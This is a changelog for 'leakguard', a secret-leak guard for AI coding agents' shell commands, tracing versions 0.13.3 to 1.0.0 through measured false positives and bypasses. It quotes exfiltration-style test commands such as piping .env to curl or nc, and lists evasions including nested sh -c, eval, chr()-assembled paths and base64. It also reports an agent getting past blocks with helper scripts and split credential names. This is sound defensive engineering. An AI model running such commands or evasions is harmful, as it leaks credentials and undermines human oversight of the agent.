# Changelog

All notable changes to `leakguard` are documented here.

## [1.0.0] - 2026-12-10

**BREAKING: leakguard is no longer a runtime extension.** The repository becomes
what it already was in practice: a betterleaks detection policy, a fail-closed
commit gate, and the scripts that keep both installed. All pre-action tool-call
judgement and output redaction are removed.

### Motivation (measured, not estimated)

One real session was used as the input: 6,542 commands through the pi host, engine
1.9.0, a full VPS migration. It produced **182 blocked tool calls**, and 158 of
those were followed by another command on the same topic. The block moved the
work; it did not stop it.

- **37 of the 182** printed only a name, a shape or one permission bit and never a
  value: `cat ~/.ssh/id_ed25519.pub` (a PUBLIC key), `chmod 600` on a secrets file
  (a tightening), `.env.example` (a template), `rsync --exclude=server.env` (the
  command that EXCLUDES the secret), and prose in a `--purpose "…"` string that
  merely named a path.
- **The same intention got opposite verdicts.** `ssh h 'ls ~/.secrets/' | wc -l`
  passed while `… | sort` was blocked. `chmod 600` was blocked while `chmod 700`
  was not.
- **10 blocks were followed by a helper script**, and two of those helpers read a
  credential through a path assembled at runtime — `chr(126)+chr(47)+…` — which no
  argv pattern can see. Replayed against the code as it stood, four one-line
  evasions passed unblocked: a helper in `/tmp`, `python3 -c` with an assembled
  path, `chr()`, and `base64 -d`.
- **179 of the 182 still blocked** at the moment this change was made, so the
  false-positive set was not historical residue: it was the current behaviour.
- `/leakguard allow-once` — the escape hatch the block message advertised — was
  used **zero** times, because the same message explained that it does not release
  a blocked tool call.

A layer that is wrong 37 times out of 182, and is bypassed in one line by an agent
that simply writes a file, is not a boundary. It is cost: 182 turns, plus a
tutorial in ten ways around it. The one thing it demonstrably did was redact 11
tool outputs, which is the job of the gate and of the scanner, not of a regex set
in front of every shell command.

### Removed

- Pre-action judgement: `index.ts`, `security.ts`, `llm-hints.ts`, `shape.ts`,
  `engine.ts`, `red-proof.ts`, `describe-file.ts`, `core/egress.ts`,
  `core/shell-lex.ts`, `core/path-guard.ts`, `core/engine-client.ts`.
- Output redaction (`tool_result`), `[LEAKGUARD_REDACTED]`, and the audit log.
- The pi extension and the OpenCode plugin (`packages/`), plus `install-oc.sh` and
  `sync-core.sh`. **Nothing protects an agent session at runtime after this.**
- The `/leakguard mode|allow-once|trust|describe|stats` commands.
- `lg-private-key-header`: measured value-level, on a real private key block the
  engine's own `private-key` rule fired AND this one fired again on the header, so
  one key became two findings and was redacted twice. Its only exclusive coverage
  was a header with no valid body — payloads that carry no key material and are
  not a leaked credential. 5 local rules -> 4.
- 13 test files and the `tsc`/`tsx` toolchain. Nothing here compiles any more.

### Fixed by removal, not by another regex

Every case in the list above is a false positive that no longer needs a rule to
exclude it. `.pub` is public, `chmod 600` tightens, `.example` is a template,
`--exclude` subtracts, and a `--purpose` string is prose. The previous answer to
"this rule is wrong" was a new pattern, and each new pattern produced the next
false positive; the deleted layer had 31 regexes that were once added this way.

### Kept, and why

- `config/betterleaks.toml` — the detection policy, 4 `lg-*` rules covering gaps
  the engine declines to match, and 5 path allowlists scoped with `targetRules`.
  Measured: against purely innocent text (`password = "changeme"`, a
  `BEGIN CERTIFICATE` header, `${ANTHROPIC_API_KEY}` as a placeholder) the
  engine's stock config reports `generic-password` in `src/`, `docs/` and
  `.env.example`; this policy reports nothing, while still catching all seven
  real-token shapes in `verify-engine.py`.
- `hooks/pre-commit` — fail-closed, scans the staged diff, chains to repo-local
  hooks. It is now the only place where a verdict changes an outcome.
- `scripts/install-engine-config.sh`, `scripts/verify-engine.py`,
  `scripts/ensure-engine.sh`, `scripts/check-installs.sh`.

### Migration

1. Remove `"git:github.com/calionauta/leakguard"` from `packages` in
   `~/.pi/agent/settings.json`, **or pi fails to load the extension**.
2. Remove `~/.config/opencode/plugins/leakguard/`, **or OpenCode fails to load the
   plugin**.
3. Delete `~/.pi/agent/leakguard.json` and `~/.pi/agent/leakguard-audit.jsonl`.
4. `scripts/install-engine-config.sh --check` to confirm the installed policy is
   the reviewed one, and `python3 scripts/verify-engine.py` for the nine checks.
5. The gate is unchanged: `~/.git-hooks/pre-commit` plus `core.hooksPath`.

Nothing warns you that runtime detection is gone, because nothing is running to
warn you. That silence is deliberate and it is the part to internalise.

## [0.13.9] - 2026-12-08

The detection policy had no home. `config/betterleaks.toml` existed only at
`~/.config/betterleaks/`: in no repo, on one machine, so no rule could be
diffed, reviewed, or tested — and a fresh host silently ran the engine's bare
defaults. That is how the custom-rule count reached eight while the engine
already covered half of them, with nothing recording whether any given rule was
still needed.

Measured before changing anything, against engine 1.9.0 (471 rules), with
realistic random bodies — **not** literals like `abcdefghijklmnopqrstuvwxyz`,
which the engine allowlists globally and which had made an earlier sweep report
two healthy rules as dead.

### The config is versioned now

`config/betterleaks.toml` is the source; `scripts/install-engine-config.sh`
installs it, validates it with the engine, and backs up what it replaced.
`--check` reports drift and changes nothing, so the pi checkout, the OpenCode
plugin, the git hook and `verify-engine.py` all read the same file.

### Removed — three rules that only double-reported

Measured **value-level** (not "does the rule fire" but "does it report bytes the
engine already reported"): `lg-stripe-key`, `lg-github-token` and
`lg-google-api-key` were each a SECOND finding on the same value, never a first
one. 8 rules -> 5.

- `lg-stripe-key`: stock covers `[sr]k_(test|live|prod)…`; the `lg` rule was a
  strict subset (live only, no `sk_test`).
- `lg-github-token`: stock covers every classic prefix **and**
  `github_pat_<82>`. The only thing it added was `ghp_<20..35>`, a length the
  vendor does not issue.
- `lg-google-api-key`: stock is `AIza[\w-]{35}`. This file claimed for weeks that
  `\w` was narrower than `[0-9A-Za-z_-]`; it is not — the sets are identical. The
  rule was a character-for-character copy that only added `AIza<36>`.

Deleting them exposed why they had survived review: **their loose bounds were what
made the suite pass.** `engine.test.ts` fed `github_pat_` + 36 chars (real ones
are 82) and a Slack token with one numeric group (real ones have two);
`security.test.ts` fed `"a".repeat(36)`, which the engine allowlists as a
non-credential. Every one of those was caught only by the duplicate rule. The
fixtures now use the length the provider actually issues.

### Fixed — the same secret reported twice

`detectAll` deduplicated only the residual patterns, never the engine's own
findings, so any rule overlap surfaced as two findings for one value ("2 secrets"
in the block message for one). Findings are now deduplicated by **span** (value +
line + columns), highest confidence first, so two rules agreeing about the same
bytes collapse to one while the same value at two positions stays two — the
second occurrence still has to be redacted. The position-aware key was necessary:
deduplicating by value alone left a token unredacted when it appeared in both a
JSON key and a path, caught by `redproof.test.ts`.

`lg-slack-token` narrowed to the legacy `xoxs` prefix (stock covers b/a/p at real
length plus legacy `r`), and `lg-hashicorp-vault-token` now matches only the
20–89 char range the engine's 90–120 range skips, so neither overlaps stock.

### Fixed — the QA shapes

- `lg-anthropic-openai-key` matched ordinary kebab-case words: `sk-task-2026-…`,
  `sk-cache-invalidation-worker`, `sk-learn`. A native `filter` now drops values
  that are 2+ lowercase word segments. Two earlier versions of this filter were
  wrong in opposite directions and the suite caught both — `[a-z]` alone dropped
  real mixed-case keys, and "all lowercase" alone dropped real all-lowercase
  digest keys.

### Moved — the identifier predicate left TypeScript

`isIdentifierNotSecret` in `core/engine-client.ts` became an `[[allowlists]]`
entry scoped to `generic-*`. The engine already expresses this, and its own
`generic-api-key` carries a ~2000-entry stopword filter of the same kind; a
second implementation in another language could only drift, and could only be
tested by hand-constructing a finding instead of scanning a payload.

The blanket `confidence !== "low"` filter that briefly replaced it was wrong and
is gone: `generic-password` and `generic-credential-uri` are both low-confidence
and both catch real leaks. `security.test.ts` caught that in one run, which is
the argument for the decision living in the rules rather than at the call site.

### Used, instead of discarded — `ValidationStatus`

218 rules can ask the provider whether a finding is live. The field was dropped
in `RawFinding`. It is now carried, and `--validation` is enabled **only** in
`hooks/pre-commit`: measured 0.05s → 0.29s on a 14 KB payload, because it calls
out to providers. A per-tool-call scanner should not contact third parties each
time; a commit is one run, in front of a human, where the verdict is worth it.
The hook bounds it at 20s and falls back to the same scan without validation.

### Fixed — the hook could hang forever

Installing it to `.git/hooks/pre-commit` made step 4 ("chain to the repo's own
hook") `exec` itself recursively: the commit never finished and never failed.
It now compares resolved paths and stops when it *is* the local hook. A gate
that hangs is worse than one that blocks.

### The test that would have caught all of this

`verify-engine.py` gained two checks: config drift (check 7) and a two-sided
behaviour test (check 8) over 13 fixtures assembled at runtime — 6 shapes that
must stay quiet, 7 real token shapes that must still fire. One-sided would have
missed the exact bug above, twice.

## [0.13.8] - 2026-12-08

A red-proof: a blocked command was re-read against the corpus, and the rule
that produced it turned out to be text-scoped in a project that had already
moved its invocation rules to the lexer. 13 of 8,090 replayed commands stop
blocking; **0 newly block**; the 2 real leaks still block.

### Fixed — `-u` was read as basic-auth anywhere in the command

A real session was blocked twice for "egress command embeds inline basic-auth
credentials" while running a python heredoc that printed a UTC timestamp:

```
python3 - <<'PY'
print(os.popen("date -u +%Y-%m-%dT%H:%M:%SZ").read())
PY
```

Nothing was sent. The rule was

```
/(?:-|--)u(?:ser)?\s+[^\s:]+(?::[^\s]+)/i
```

applied to the whole dequoted command. `date -u +%H:%M:%SZ` contributes
`-u +%H:%M:%SZ`, whose `%H:%M` parses as username and password. The failure is
structural, not a missing escape: a whole-string test cannot know that `-u` is
UTC to `date(1)`, unique to `sort(1)` and update to `tar(1)`, and cannot know
that a heredoc body is an input document rather than a command.

The rule is now scoped to an **invocation** — which command runs, with which
arguments — via the new `shellInvocations()`. A flag only counts on a tool that
reads it (`BASIC_AUTH_TOOLS`), the operand must look like `user:password` (`%`
rules out a strftime format), and a body that is not fed to a shell is not source
at all.

### Fixed — the same class in three more rules

Measured on the same replay, all text-scoped, all now scoped to what they are
actually about:

- **`ssh deploy@host 'date -u …'`** — matched the credentialed-URL rule and, in
the `-u` form, basic-auth. A remote command is source, and `ssh user@host` has a
    username but no password, so the credential is the **password**: the URL test
    now requires `user:password@host`. `scp deploy@host:` and
    `git push git@github.com:…` pass.
- **A header written INTO a file** — `cat > notes.md <<'MD' Authorization: Bearer
    … MD` blocked as egress. Bodies are stripped before the header rule runs, so a
    document is a document. Editing this repo hit it repeatedly.
- **A URL inside a heredoc body** — same cause, same fix.

### Kept deliberately tight

Loosening cost one real detection, caught by the existing suite and restored as
its own rule rather than by re-widening a text scan:

- A secret header with a **URL literal** next to it still blocks, even with no
    egress tool in command position. That covers interpreter payloads
    (`requests.post(url, headers={…})`) and command fragments
    (`Authorization: Bearer … curl https://…`), both of which the old word-grep
    caught by accident when `https` matched as an egress tool.
- A **credentialed URL** blocks whatever the tool, because the tool list cannot
    gate it: `git clone https://u:p@host/r.git` sends a credential and `git` is
    not a network tool.
- A secret header in an **interpreter's argv** (`python3 -c "…headers=…"`)
    blocks. Interpreters are not in `EGRESS_TOOLS` — `python3 script.py` must not
    read as egress — but their argv is an instruction, unlike a heredoc body they
    read.

### Why this took three passes

The first two attempts traded one text rule for another and each time the suite
caught a real detection going silent (5 cases, then 2). The lesson, now reflected
in the code: a credential rule is about an **argv**, so it must be evaluated
against an invocation list; a content rule is about **text**. Mixing the two is
what produced every case in this entry.

`shellInvocations()` is the primitive. It reports command name + argv for every
command a shell will run — outer line, `ssh HOST '…'`, `sh -c '…'`,
`docker exec … sh -c '…'` — drops heredoc bodies, and keeps a body fed to a shell
as source. It also refuses to report a heredoc **delimiter** as a command, which
is a phantom argv that would otherwise sit in command position.

Tests: `egress-basic-auth-fp.test.ts`, 11 cases, both hosts
(`pi-leakguard` and `oc-leakguard`) asserted to agree on every one.

## [0.13.7] - 2026-12-08

Replay of **164 distinct blocked bash commands** from this machine's own session
corpus (`~/.pi/agent/sessions`, 2026-12 onward), scored by calling
`checkBashExfil` and `checkBashWords` directly on each command. Baseline was
already-broken versus what the previous entry claimed: the corpus still held 68
blocks, not 30, and the largest class was **not** a real leak.

After this release: **52** blocked, of which 31 are the `ssh` + sensitive-path /
credential-name class that this release deliberately does NOT loosen.

One **false negative** was found and fixed; it outranks every tuning item below.

### Security — a heredoc fed to a REMOTE shell was not seen as source

`ssh h 'sh -s' <<'EOF' … EOF` runs the body on the remote host, but
`heredocsFedToShell()` only looked for a shell in
**command position** (plus `docker exec`). The local equivalent
(`sh -s <<'EOF'`) was caught; the `ssh` spelling returned clean from both
`checkBashExfil` and `checkBashWords`. `ssh h sh <<'EOF' … env … EOF` was clean
too.

The witness test is now one function, `heredocReaderIsShell()`, asked of the
outer line **and** of every segment `shellSourceSegments` descends into, so
`ssh h 'sh -s'`, `ssh h bash` and the local spellings cannot drift apart again.

This had to land **before** the path-layer loosening below, otherwise stripping
inert heredoc bodies would have opened a hole rather than removed a false
positive. Both halves are asserted:
`ssh h 'sh -s' <<EOF env EOF` blocks, `cat > notes.sh <<EOF env EOF` does not.

### Fixed — heredoc bodies that are DATA were read as file access

`cat > t.ts <<'TS' … ".env" … TS` blocked as a sensitive-path read, because the
path rule scanned the whole segment including a body no shell will ever run.
7 of the measured commands were this shape — the model was blocked from writing
the test that would prove the blocker wrong. The exfil layer already stripped
inert heredocs (`stripHeredocBodies`); the path layer now agrees, and shell-fed
bodies are re-judged as their own segment.

### Fixed — a search PATTERN is a needle, not a file

`grep -rn "credentials.json" src/` looks *for* that string; it does not open the
file. `shellWords` strips the wrapping quotes, so the pattern arrived bare,
resolved to a sensitive path and blocked a repo-wide grep for a symbol. 4 of 36
unique blocked commands were this shape (`auth.json`, `process.env`, `API.Key`,
`.pem`).

The exemption is **one operand wide**, recognised by position
(`searchPatternOperandIndex`), and void under `-f`/`--file`, where the pattern is
read *from* a file. `grep x .env` still blocks, because `.env` is not the
pattern; `cat "auth.json"` is not a search at all and still blocks.

### Fixed — the names-only remedy was blocked by the dump rule

`printenv | grep -o '^ENGRAM[A-Z_]*'` and `env | cut -d= -f1` are the remedy the
block message itself prints ("Need a count, a yes/no, or the key NAMES?"), and
both were blocked by the same rule as `env`. `reducesDumpToCount` is now
`reducesToNamesOnly` as well: a names shape passes only when the sink is a
`grep -o` whose pattern `isNamesOnlyPattern` accepts (shared with the
sensitive-path layer so the two cannot drift), or `cut -f1` without `-c` and
without a field range.

Rejected because they print VALUES: `grep -i word`, `grep -o 'secret'`,
`cut -d= -f2`, `cut -c1-40`, `cut -d= -f1-2`, `sort`, and every names-only sink
followed by an egress (`… | nc host 9999`).

### Fixed — committed env templates were unreadable

`.env.example`, `.env.sample`, `.env.template` and `.env.dist` are the files
`.gitignore` is written *around*: placeholders, tracked on purpose. An exact-name
list, not a `.env.*` wildcard, because `.env.local` and `.env.production` hold
real values and still block.

### Deliberately NOT loosened

The 31 remaining `ssh` blocks of shape `ssh h '… ~/.picoclaw/.security.yml …'`
are kept. The name set (`authorization|token|secret|password|…`) and the path
list (`~/.ssh/`, `.env`, `.security.yml`) are the conservative layer, and a value
reaches `.security.yml` exactly the way it reaches `.env`. The `hasNamedSecretValue`
test was measured against these and is **not** what blocks them, so there is no
false positive left to chase — only the plain "remote command naming a credential
store" rule, working as designed.

### Also changed

* `reducesDumpToCount` → `reducesToNamesOnly`; `checkPathSensitivity` gained the
  template exemption; `searchPatternOperandIndex` added; `unquoteOperand` was
  written, measured to be a no-op (`shellWords` already unquotes), and removed.
* `npm run typecheck` clean; **367** tests pass (361 before, 6 new), including
  the 97-case adversarial suite.

## [0.13.6] - 2026-12-06

Audit of one real session (`01a2430a`, 411 entries, 1,612 tool results, 83 bash
blocks, 94 audit entries). Every item below is measured against that transcript,
and `session-2026-12-06.test.ts` replays the actual commands.

Answers to the two questions that started it: **was it active? yes** — 83 blocks,
91 redaction placeholders, 7 `redact` audit events, 0 surviving secret-shaped
strings, engine pinned and healthy. **Was the instruction right? no** — 76 of 83
blocks carried advice that did not address what was blocked.

### Fixed — two bash block sites never passed `pattern`

`blockMessage()` builds its message from a `BlockContext`, and `remedyFor()` keys
the remedy on `ctx.pattern`. The exfiltration site (`index.ts:647`) and the
command-scan site (`index.ts:694`) built their context without it, so every block
from either fell through to the generic fallback: *"treat the value as live, do
not print it"* — for commands where nothing had been read at all (`ls
/etc/sudoers.d/`, `scp file.py`, a `git commit`). `classifyBashBlock()` now
translates each detector reason into the pattern family it belongs to, and every
curated family has its own remedy. Replayed: 0 of 79 blocks reach the fallback.

The same omission was fixed at the obfuscation, egress, taint and payload sites.

### Fixed — `/leakguard allow-once` was advertised and does not unlock a tool call

The escape hatch told the model to ask for `allow-once`. `state.allowOnce` is only
consulted by `redactToolResult`; no `tool_call` path reads it, so 83 messages
offered a lever that could not work — and the audit records **0** allow events.
The hatch now says what actually releases a blocked call (a mode change or the
confirm prompt), and names what `allow-once` really does: pass one already-redacted
*output* through.

### Fixed — the repeat counter never left 1

`intentSignature` included `body.length`, so every retry that added a word or a
quote landed in a fresh bucket. Across 83 blocks the repeat warning fired zero
times — the exact mechanism `llm-hints.ts` exists to provide. The key is now the
SET of credential names and sensitive paths being touched, so a cosmetic rewrite
is the same intent while a different file is a different one. It also no longer
collapses both to `generic`: `cat .security.yml` and `cat config.json` are now
distinguishable.

### Fixed — advice the enforcement refused

The block message recommends naming a file without opening it. The path layer
blocked exactly that: `ls .env`, `stat -c %a auth.json`, `wc -l`, `test -f`,
`git ls-files` all returned "references protected path". That is worse than no
advice — it spends a turn and teaches the model the message cannot be trusted.
Metadata verbs are now judged per executed segment and exempted, while anything
that can print a line keeps the normal transform check (`wc -l .env | xargs cat`,
`ls .env && cat .env` and `git show HEAD:.env` still block).

Applying the same exemption to the exfil layer means `ssh` no longer turns every
sensitive path word into exfiltration: **33 of 79** blocks were `ssh` + a path in
a commit message or a `sed` script.

### Fixed — prose was read as a file being opened

The exfil path test ran on the raw segment, so a path named inside a commit
message, an `echo` banner or a `sed` script counted as a file read. This is the
same quoted-data bug 0.13.3 removed from the env-dump rule, surviving one layer
over. `withoutQuotedData()` blanks quoted spans and `#` comments before the path
test — **28 of the 33** remaining exfil blocks were this shape — while a quoted
*operand* (`cat ".env"`, `tar czf - '.env'`) still blocks.

The model's response to these two is now recorded in the tests: it had begun
moving payloads into helper files and concatenating names (`"to" + "ken"`) to get
around the checker. A guard that teaches its own bypass is the failure this
release is about.

### Fixed — a hyphenated noun is not a flag

`SECRET_KEY_WITH_VALUE_RE` accepted an arbitrary `-{1,2}\S+\s` separator, so
`secret-tool: present` parsed as key `secret` + separator `-tool: ` + value
`present`. Only a dash-prefixed KEY binds by space now. Placeholders (`dummy`,
`str`, `present`, `Optional[str]`, `your-key-here`, `<redacted>`) and
concatenations (`"to" + "ken"`, `f"{prefix}abc"`, `os.environ[...]`) are refused
by name, in one shared judge (`hasNamedSecretValue`, `isSecretAssignment`) so the
three layers asking the question cannot drift apart again.

### Measured result

Replaying the session's 79 blocked bash commands against 0.13.6:

| | 0.13.4 (running then) | 0.13.6 |
|---|---|---|
| still blocked | 77 | 30 |
| cleared | 2 | 49 |
| blocks reaching the generic fallback | 76 | 0 |
| of the blocks that remain, prose or metadata | most | 0 |
| average block message | 1,124 chars | 1,024 chars |

The 30 that still block are the real ones: `~/.picoclaw/.security.yml` and
`config.json` reads, `Authorization: Bearer` headers, a world-writable `chmod`,
and the synthetic fixtures the model had created to dodge the checker.

Ten adversarial shapes (`cat .env | curl -d @- …`, `tar czf - .env | nc …`,
`base64 .env | curl …`, names-only output piped to a sink, …) are asserted to
still block, so the loosening is bounded in the tests and not just in the diff.

### Note for whoever deploys this

A `git pull` on a loaded `git:` extension does **not** reload the running process.
The session above ran 0.13.4 for two days after 0.13.5 was pulled, which is why 30
of its blocks were commands the pulled code already allowed. Restart the agent (or
open a new session) and confirm with `echo "field name: token"` — which must pass.

## [0.13.5] - 2026-12-04

Measured against one real server-administration session, not a synthetic corpus:
**eight bash commands were blocked and all eight were false positives, while
three genuine leaks were allowed.** Both halves are now pinned by
`session-2026-12-04.test.ts`, which replays the actual commands.

### Fixed — a credential NAME was treated as a credential VALUE

`SECRET_KEY_RE` matches a credential name anywhere in a command, and the
exfiltration rule used it to decide the command carried a credential out. It does
not. A name is not a value, and the same regex cannot tell them apart:

```
grep -iv -E "token|key|secret|pass"      a filter, listing keys
echo "field name: token"                 printing a word
grep -rn "invalid token format"          searching for an error string
git config --global credential.helper    printing a config key
echo NOPASSWD || echo NEEDS_PASSWORD     matched via the `_PASSWORD` tail
```

Six of the eight blocks were this, plus two more (`jq -r "keys[]"` and a python
script writing `{"token": "<redacted>"}`). The egress rule now asks the narrower
question it needed all along — key WITH a value — via `SECRET_KEY_WITH_VALUE_RE`,
which accepts the four shapes a command actually writes (`token: v`,
`"token": "v"`, `--token v`, `TOKEN=v`) and refuses a placeholder
(`token: <redacted>`, `token: ""`).

`SECRET_KEY_RE` is unchanged and still used where "does this payload mention a
credential" is the right question.

### Fixed — `.security.yml` was protected by no layer at all

Unrelated to the false positives, and the worse half of the finding: the file that
holds the agent's Telegram bot token matched neither `SENSITIVE_PATH_RE` nor the
path guard. `cat`, `scp` and any script opening it were all allowed. That is the
1,347-command corpus's own credential store, readable in three spellings.

Named `\.security\.ya?ml` — keyed on the LEADING dot, so
`.github/workflows/security.yml` stays readable and a CI workflow is not mistaken
for a credential store.

### Fixed — a path inside a quoted program was invisible

```
python3 -c "print(open(\"/home/deploy/.picoclaw/.security.yml\").read())"
```

The path ends with an escaped quote, and `SENSITIVE_BOUNDARY` did not include a
backslash, so the boundary never matched. The plain `cat` form of the SAME file
blocked. One spelling through a program that escapes its quotes was a blind spot;
`\` is now in the delimiter class.

### Not a false positive — an unverifiable redaction still blocks

`sed "s/token: .*/token: <redacted>/" ~/.picoclaw/.security.yml` over ssh was
blocked and stays blocked. The replacement text is a placeholder, but the PATTERN
is a regex, not a proven redaction: it copies any value that fails the match, and
its output leaves the machine. The same command without the ssh transport is
allowed, which is the difference between "the path is protected" and "the path is
leaving". Both directions are asserted.

### Method

The first attempt replaced the path rule with the path guard's `blockedPathReason`
— which broke four true positives, because that helper only inspected command
ARGUMENTS and so could not see `< ~/.env` (a redirect) or `-d @file`. The path half
was reverted; only the name/value half was the actual bug. The seven new tests
exist because that mistake was invisible until the existing suite caught it.

## [0.13.4] - 2026-12-04

Gap analysis on 0.13.3 itself. Everything below is a hole that 0.13.3 left open
or introduced, found by attacking the fix rather than re-running it.

### Fixed — the same bug survived in the OpenCode host

0.13.3 fixed the env-dump rule in `security.ts` and left `core/egress.ts`
untouched: `EXFIL_INVOCATION_RE`, `SENSITIVE_PATH_RE` and `ENV_DUMP_RE` had all
drifted from their `security.ts` counterparts, so the two hosts applied different
rules to the same command. `core/egress.ts` is what `oc-leakguard` actually runs.

Measured on the same corpus, `checkEgress` blocked 2 commands that 0.13.3 had
just proven were false positives.

- `EXFIL_INVOCATION_RE` had its wrapper prefix as a standalone alternative, so
  `sudo ls -la` reported a network invocation and `env | sort` was blocked as
  "egress combined with an environment dump". The suggestion `grep '^[A-Z_]*='`
  from the block message itself was blocked by this.
- Fixing the pattern broke the other direction: `env FOO=1 nc host` and
  `env -u PATH nc host` stopped being recognised, because no pattern can skip an
  assignment between the wrapper and the tool. Invocation is now decided by the
  lexer's `unwrapWord`, which already had to solve that.
- The two checks now answer different questions explicitly: "does this print
  secrets" (`checkBashExfil`) and "does this send them out" (`checkEgress`).
  A dump with no network tool blocks the first and passes the second.

### Fixed — a duplicated wrapper loop skipped the wrong words

`security.ts` kept its own copy of the wrapper-stepping loop, which skipped flags
but not their values. `sudo -u deploy env`, `sudo -u deploy -g x env` and
`timeout 5 env` all stepped to the wrong word and the dump went unseen. Both
hosts now call `unwrapWord`, and `WRAPPER_TAKES_DURATION` teaches it about
`timeout 5`.

### Fixed — nesting depth was the wrong bound, and a real bypass

The dispatch walk capped recursion at depth 4. Alternating quote types keeps a
real shell parsing valid source at every level, so each extra level costs an
attacker about eight characters — six levels of nested `sh -c` around a dump is
73 characters and evaded detection entirely.

Raising the cap does not help: at 32 the bypass simply moves to 33, at about 270
characters. The walk is now bounded by total bytes examined (`MAX_SOURCE_BYTES`),
which is linear in the input however it is nested, and `walkShellSource` reports
`exhausted`. Both hosts treat exhaustion as suspicious rather than clean, so a
truncated walk can never read as "nothing found". Measured: realistic commands
never approach the budget; a 1 MB pathological input is rejected rather than
scanned.

The DEPTH bound still had to report too: it is only there to keep a pathological
input off the stack, and it was stopping silently, so 200 nested `eval` levels
(about 1,400 characters) came back as "no dump found" while 100 levels were
caught. Both bounds now set `exhausted`, and both hosts fail safe on it.

### Fixed — the dequoted-regex false positive survived on the pi host

0.13.3 fixed this for the env-dump rule but `checkBashExfil` still judged egress
invocation with `EXFIL_INVOCATION_RE` against a DEQUOTED copy, where a separator
inside a quoted argument is indistinguishable from a real one. It blocked

```
rg -n "start; curl upload" --glob '!.env' docs.md .env.example
```

— a search for the words "curl" and "upload" in a doc, next to a path whose
NAME contains `.env`. No network, no secret. Both hosts now decide invocation with
`hasEgressInvocation`, one implementation.

`EXFIL_INVOCATION_RE` remains exported but is no longer consulted by either host.
The lexer catches every genuine invocation it did, measured on nine hand-built
shapes and 1,347 real commands, and adds no false positives.

### Fixed — `eval` was invisible to both rules

`eval` runs its arguments as shell source in bare AND quoted form (verified
against a real shell), so the tool sits in argument position with no `-c` flag to
mark it. `eval curl x` was reported by neither the egress rule nor the dump
rule; `eval env` was invisible for the same reason. Both are caught now.

### Fixed — the block message recommended commands it then blocked

Its option 2 tells the agent to ask for "a count, a yes/no, or the key NAMES
only". Measured against itself, four of those recipes were blocked:

```
BLOCK  env | wc -l            count of the environment
BLOCK  printenv | wc -l       same
BLOCK  env | grep -o '^[A-Z_]*='   names only, live env
allow  grep -o '^[A-Z_]*=' .env    names only, from a file
```

A count of the environment is not the environment, so `wc -l` printing a number
is now allowed as a pipeline's last stage — and only `wc` with `-l`/`-w` on a
stage carrying no shell syntax. `env | wc -l | tee x`, `| cat`, `> out.txt` and
`| (wc -l; env)` all still block; each was checked rather than assumed.

The names-only gap is NOT fixed. `env | cut -d= -f1` and
`env | grep -o '^[A-Z_]*='` remain blocked while their file equivalents are
allowed, because deciding "this filter prints only the part before `=`" on a
live stream needs the same per-program reasoning that `isNamesOnlyInspection`
does for files, and getting it wrong leaks the value. Left as it is, and said out
loud here rather than implied to be finished: the message's option 2 is accurate
for a file and overstates what is possible for a live environment.

### Fixed — the default SSH private key was not sensitive material

`SENSITIVE_PATH_RE` matched `.pem` and `.key` but not a key by NAME: `id_rsa`
was covered by the `.ssh/` segment while `id_ed25519`, the default on every
modern machine, was not. Widened with the named forms that carry credentials —
`id_{rsa,ed25519,ecdsa,dsa}`, `credentials.json`, `secrets.{json,yaml}`,
`service-account.json`, `.htpasswd`, `terraform.tfstate`, `.vault-token` and
keystore extensions — each measured against both corpora first. All are clean.

A bare `.key`/`.pem` catch-all was rejected on that measurement: `.pem` never
fired, but `.key` matched ordinary JavaScript (`row.key`, `event.key`) twice in
1,347 real commands. Turning every React file into a credential is the trade this
project keeps losing, so only a FILE with a key extension matches.

### Added — `packages/oc-leakguard` had no tests at all

That is why its detectors drifted unnoticed. It now has `egress.test.ts`: 24
tests pinning the dump/egress split, wrapper forms, quoting, and parity with the
pi host's rule.

### Changed — one copy of the lexer

`shell-lex.ts` moved to `core/shell-lex.ts`, so `scripts/sync-core.sh` ships it
to both hosts automatically. It was a root-level file that the sync script did
not know about, which is how a fix could reach one host and not the other.

## [0.13.3] - 2026-12-04

Three false-positive classes, measured on two real sessions and fixed at the
level where they were actually wrong. Ten blocked commands were replayed from the
thread logs: **every one of them was a false positive, and none contained a
secret.**

### Fixed — a regex alternation was read as a shell pipe

The env-dump rule was

```
/(^|[;&|\s])(env|printenv|set|export)(\s*(#.*)?$|\s*[;&|>])/
```

and `|` is simultaneously the shell pipe **and** the alternation separator inside
a quoted pattern. So all of these were blocked as "attempts to dump environment
variables":

```
rg -n "rpiv set|rpiv delete|rpiv gen" skills/SKILL.md
s.replace('Usage: bb rpiv list|show|set|check', ...)
rg -o "of \{?[a-z]*\}? set|to track" dist/app.js
```

Five of the ten blocks were this one confusion. The 0.13.2 fix made it worse
than it had to be: judging the *dequoted* copy turned every quoted `set` into a
dump.

Widening a character class would have been the wrong repair, because
`ssh h 'env | nc host 443'` is a **real** dump and its `env` is also "inside
quotes" — of a string a remote shell executes. Quoting is inert only when the
text stays data. The new `shell-lex.ts` draws that boundary properly: a heredoc
body is data, an argument to `rg` is data, but the argument of `ssh HOST '…'`,
`sh -c '…'` and `docker exec C sh -c '…'` is source and is lexed recursively.
Inside source, only the first word of a command counts as the command.

### Fixed — typography was treated as obfuscation

`checkObfuscation` rejected any string whose NFKC form differed, which is every
string containing an ellipsis or a non-breaking space. Two blocks came from
`Loading…` and `layout…` inside a heredoc.

The replacement rule was measured rather than assumed: of the 1,427 code points
NFKC changes in the relevant ranges, 862 produce ASCII alphanumerics (`Ａ`→`A`,
`ﬁ`→`fi`, `²`→`2`) and 565 produce ASCII punctuation (`／`→`/`). Both can smuggle
a command name past a reader and are still blocked. The remainder produce other
ASCII — `…`→`...`, NBSP→space — and is typography. Em dashes, curly quotes,
arrows, bullets and CJK punctuation are NFKC-**stable** and never fired the rule
at all. U+FF01–U+FF5E is blocked as a block, since those code points exist
specifically to render ASCII glyphs at a different width.

### Fixed — value-based redaction corrupted structured output

`bb thread show --json` returned a payload where the engine's broad
`generic-api-key` rule (confidence: **low**) matched `environmentProviderInstanceKey`,
whose value was a thread id. Redaction replaced every occurrence of that value,
including the same id inside an unrelated worktree **path** in another field:

```json
"path": "/…/worktrees/[LEAKGUARD_REDACTED] — API Key Assignment/plugin"
```

The agent asked for JSON and received structurally valid JSON with a field
destroyed.

Redaction is now **span-based**: the engine reports `StartLine`/`StartColumn`/
`EndColumn`, so only the reported span is replaced. (Verified while fixing this:
`EndColumn` is 1-based and **end-inclusive** — a 40-char value starting at column
7 reports `7..46`. Treating it as exclusive silently skipped every finding.)
Value-based replacement remains only as the fallback for findings without
coordinates.

A low-confidence `generic-*` hit whose value is shaped like a naming-scheme id
(`thr_6qqea3q6mz-1`, a UUID, a git hash, a `word-word` slug) is no longer treated
